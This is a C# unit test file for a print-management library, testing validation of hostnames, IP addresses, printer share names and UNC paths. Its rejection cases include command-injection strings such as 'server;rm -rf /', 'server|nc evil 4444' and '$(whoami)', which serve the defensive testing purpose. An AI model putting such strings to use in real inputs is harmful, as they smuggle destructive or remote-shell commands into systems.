using PrintDock.Core.Targets;

namespace PrintDock.Core.Tests;

public sealed class TargetValidationTests
{
    [Theory]
    [InlineData("print-server", ServerTargetKind.Hostname, "print-server")]
    [InlineData("PRINT-SERVER.local.", ServerTargetKind.Hostname, "print-server.local")]
    [InlineData(" 192.168.1.50 ", ServerTargetKind.IPv4, "192.168.1.50")]
    [InlineData("::1", ServerTargetKind.IPv6, "::1")]
    [InlineData("[2001:db8::1]", ServerTargetKind.IPv6, "2001:db8::1")]
    public void ServerTarget_ValidInputs_Normalize(string input, ServerTargetKind kind, string host)
    {
        Assert.True(ServerTarget.TryParse(input, out ServerTarget? target, out _));
        Assert.Equal(kind, target!.Kind);
        Assert.Equal(host, target.Host);
    }

    [Theory]
    [InlineData("")]
    [InlineData("   ")]
    [InlineData("999.1.1.1")]
    [InlineData("192.168.1")]
    [InlineData("010.0.0.1")]
    [InlineData("-bad-host")]
    [InlineData("bad-host-")]
    [InlineData("a..b")]
    [InlineData("server;rm -rf /")]
    [InlineData("server$(whoami)")]
    [InlineData("server|nc evil 4444")]
    [InlineData("server`id`")]
    [InlineData("server name")]
    [InlineData(@"\\server\share")]
    [InlineData("server/share")]
    [InlineData("server\nname")]
    [InlineData("2001:db8:::1")]
    public void ServerTarget_InvalidOrInjectionLikeInputs_AreRejected(string input)
    {
        Assert.False(ServerTarget.TryParse(input, out ServerTarget? target, out string error));
        Assert.Null(target);
        Assert.NotEmpty(error);
    }

    [Fact]
    public void ServerTarget_OversizedInput_IsRejected()
    {
        Assert.False(ServerTarget.TryParse(new string('a', 254), out _, out _));
    }

    [Theory]
    [InlineData("HP LaserJet", "HP LaserJet")]
    [InlineData("Máy in tầng 2", "Máy in tầng 2")]
    [InlineData("Share/", "Share")]
    public void PrinterShareName_ValidInputs_Normalize(string input, string value)
    {
        Assert.True(PrinterShareName.TryParse(input, out PrinterShareName? share, out _));
        Assert.Equal(value, share!.Value);
    }

    [Theory]
    [InlineData("")]
    [InlineData(@"share\evil")]
    [InlineData("share/evil")]
    [InlineData("share;calc")]
    [InlineData("share$(id)")]
    [InlineData("..")]
    public void PrinterShareName_InvalidOrInjectionLikeInputs_AreRejected(string input)
    {
        Assert.False(PrinterShareName.TryParse(input, out _, out _));
    }

    [Fact]
    public void SmbPrinterTarget_UncPathIsBuiltFromTypedComponents()
    {
        SmbPrinterTarget target = new(
            ServerTarget.Parse("PRINT-SERVER"),
            PrinterShareName.Parse("HP LaserJet"));

        Assert.Equal(@"\\print-server\HP LaserJet", target.ToUncPath());
    }

    [Fact]
    public void SmbPrinterTarget_IPv6UncUsesLiteralForm()
    {
        SmbPrinterTarget target = new(
            ServerTarget.Parse("2001:db8::1"),
            PrinterShareName.Parse("Share"));

        Assert.Equal(@"\\2001-db8--1.ipv6-literal.net\Share", target.ToUncPath());
    }

    [Theory]
    [InlineData(@"\\print-server\HP LaserJet")]
    [InlineData(@"\\192.168.1.50\Share\")]
    public void SmbPrinterTarget_PastedUnc_Parses(string input)
    {
        Assert.True(SmbPrinterTarget.TryParseUnc(input, out SmbPrinterTarget? target, out _));
        Assert.NotNull(target);
    }

    [Theory]
    [InlineData(@"print-server\Share")]
    [InlineData(@"\\print-server")]
    [InlineData(@"\\print-server\Share\extra")]
    [InlineData(@"\\server;evil\Share")]
    public void SmbPrinterTarget_InvalidUnc_IsRejected(string input)
    {
        Assert.False(SmbPrinterTarget.TryParseUnc(input, out _, out _));
    }
}
